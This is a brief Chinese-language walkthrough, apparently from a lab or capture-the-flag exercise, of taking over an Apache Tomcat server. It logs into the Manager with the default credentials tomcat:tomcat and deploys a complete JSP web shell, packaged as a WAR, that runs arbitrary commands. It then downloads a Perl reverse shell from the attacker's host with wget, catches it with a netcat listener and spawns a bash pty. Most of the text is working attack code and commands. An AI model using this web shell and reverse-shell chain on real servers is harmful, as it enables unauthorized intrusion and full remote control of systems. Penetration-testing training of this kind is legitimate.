### 第零步

以默认密码tomcat：tomcat进入 Tomcat Web Application Manager ，发现可以上传war文件并部署

### 写index.jsp

```jsp
<form>
    <input type="text" name="cmd">
    <input type="submit" value="Run">
</form>

<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    String output = "";
    if (cmd != null) {
        String s = null;
        try {
            Process p = Runtime.getRuntime().exec(cmd,null,null);
            BufferedReader sl = new BufferedReader(new InputStreamReader(p.getInputStream()));
            while((s = sl.readLine()) != null) { output += s+"<br>";}
        }
        catch(IOException e) { e.printStackTrace();}
    }
%>

<pre><%=output  %></pre>
```

### 打包成war文件

先将index.jsp复制进入webshell文件夹

`java -cvf webshell.war ./webshell/*`

### 上传部署

http://192.168.56.101:8080/webshell/index.jsp 就是我们的shell页面

可以执行shell命令并得到回显

### 拿到shell

- https://github.com/pentestmonkey/perl-reverse-shell/blob/master/perl-reverse-shell.pl
- 修改参数
- wget -O /tmp/shell.pl http://192.168.56.1:8000/pl.pl
- perl /tmp/shell.pl
- 正在用nc监听的本机会得到一个命令提示符
- echo "import pty; pty.spawn('/bin/bash')" > /tmp/asdf.py ; python /tmp/asdf.py 得到bash
